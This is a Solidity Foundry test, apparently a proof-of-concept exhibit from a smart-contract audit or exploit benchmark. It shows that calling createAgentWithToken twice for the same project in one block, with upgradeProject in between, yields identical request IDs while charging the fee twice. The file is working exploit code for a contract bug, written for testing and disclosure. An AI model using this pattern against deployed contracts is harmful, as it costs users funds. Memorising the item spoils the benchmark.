// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L06b1_r2 is ExhibitHarness {
    address internal user = address(0xBEEF);
    bytes32 internal pid = bytes32(uint256(0x1234));
    string internal proposal = "eyJ0eXBlIjoiREEifQ==";
    string internal url1 = "https://server1.example";
    string internal url2 = "https://server2.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        _setup();

        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.startPrank(user);
        bytes32 req1 = blueprint.createAgentWithToken(pid, proposal, address(0), url1, address(mockToken));
        // reset project so a second deployment request for the same projectId is allowed
        blueprint.upgradeProject(pid);
        bytes32 req2 = blueprint.createAgentWithToken(pid, proposal, address(0), url2, address(mockToken));
        vm.stopPrank();

        // Same block, same user, same proposal, same projectId, index hardcoded to 0 -> identical requestID
        assertEq(req1, req2, "requestIDs differ; no overwrite");
        // User paid the create-agent fee twice but only one distinct request exists
        assertEq(mockToken.balanceOf(user), 800e18, "user did not pay both fees");
    }
}

